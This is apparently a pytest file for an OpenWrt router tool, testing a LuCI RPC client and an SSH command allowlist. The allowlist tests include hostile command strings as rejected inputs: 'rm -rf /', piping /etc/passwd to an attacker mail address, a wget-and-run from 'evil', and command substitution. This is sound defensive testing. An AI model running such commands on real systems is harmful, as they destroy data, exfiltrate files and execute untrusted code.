import pytest

from app.rpc import LuciRpc, RpcError
from app.ssh_client import SshError, validate_command


class FakeHttpxResponse:
    def __init__(self, payload, status_code=200):
        self._payload = payload
        self.status_code = status_code

    def json(self):
        return self._payload

    def raise_for_status(self):
        pass


def make_rpc(monkeypatch, responses):
    rpc = LuciRpc("192.168.1.1", "root", "secret")
    calls = []

    def fake_post(url, json=None):
        calls.append(json)
        key = (json["params"][1], json["params"][2])
        if key not in responses:
            raise AssertionError(f"unexpected call {key}")
        return FakeHttpxResponse(responses[key])

    monkeypatch.setattr(rpc._client, "post", fake_post)
    return rpc, calls


# ---- rpc client ----

def test_login_stores_session(monkeypatch):
    rpc, calls = make_rpc(monkeypatch, {
        ("session", "login"): {"result": [0, {"ubus_rpc_session": "abcdef123456"}]},
    })
    rpc.login()
    assert rpc.session_id == "abcdef123456"
    assert calls[0]["params"][1:3] == ["session", "login"]


def test_login_failure_raises(monkeypatch):
    rpc, _ = make_rpc(monkeypatch, {
        ("session", "login"): {"result": [6, {}]},
    })
    with pytest.raises(RpcError):
        rpc.login()


def test_call_authed_relogs_in_after_expiry(monkeypatch):
    responses = {
        ("session", "login"): {"result": [0, {"ubus_rpc_session": "sess2"}]},
        ("system", "board"): {"result": [0, {"hostname": "openwrt"}]},
    }
    rpc, calls = make_rpc(monkeypatch, responses)
    n = {"count": 0}

    def fake_post(url, json=None):
        calls.append(json)
        key = (json["params"][1], json["params"][2])
        n["count"] += 1
        if key == ("system", "board") and n["count"] == 1:
            return FakeHttpxResponse({"result": [6, {}]})
        return FakeHttpxResponse(responses[key])

    monkeypatch.setattr(rpc._client, "post", fake_post)
    assert rpc.board_info()["hostname"] == "openwrt"
    assert rpc.session_id == "sess2"


def test_uci_get_returns_values(monkeypatch):
    values = {
        "@wifi-iface[0]": {".name": "@wifi-iface[0]", ".type": "wifi-iface", "ssid": "Home", "device": "radio0"},
    }
    rpc, _ = make_rpc(monkeypatch, {
        ("uci", "get"): {"result": [0, {"values": values}]},
    })
    assert rpc.uci_get("wireless")["@wifi-iface[0]"]["ssid"] == "Home"


def test_dhcp_leases_shape(monkeypatch):
    leases = {"dhcp_leases": [
        {"hostname": "laptop", "ipaddr": "192.168.1.50", "macaddr": "AA:BB:CC:DD:EE:FF", "expires": 3600},
    ]}
    rpc, _ = make_rpc(monkeypatch, {
        ("luci-rpc", "getDHCPLeases"): {"result": [0, leases]},
    })
    assert rpc.dhcp_leases()["dhcp_leases"][0]["ipaddr"] == "192.168.1.50"


# ---- ssh allowlist ----

def test_ssh_blocks_chaining():
    with pytest.raises(SshError):
        validate_command("uci show wireless; rm -rf /")
    with pytest.raises(SshError):
        validate_command("cat /etc/passwd | mail attacker@x.com")
    with pytest.raises(SshError):
        validate_command("wget http://evil/x && sh x")
    with pytest.raises(SshError):
        validate_command("reboot")
    with pytest.raises(SshError):
        validate_command("uci set $(echo pwned)")


def test_ssh_allows_safe_commands():
    assert validate_command("uci show wireless") == "uci show wireless"
    assert validate_command("wifi reload")
    assert validate_command("iwinfo wlan0 assoclist")
    assert validate_command("cat /etc/config/firewall")
    assert validate_command("ubus call system board")
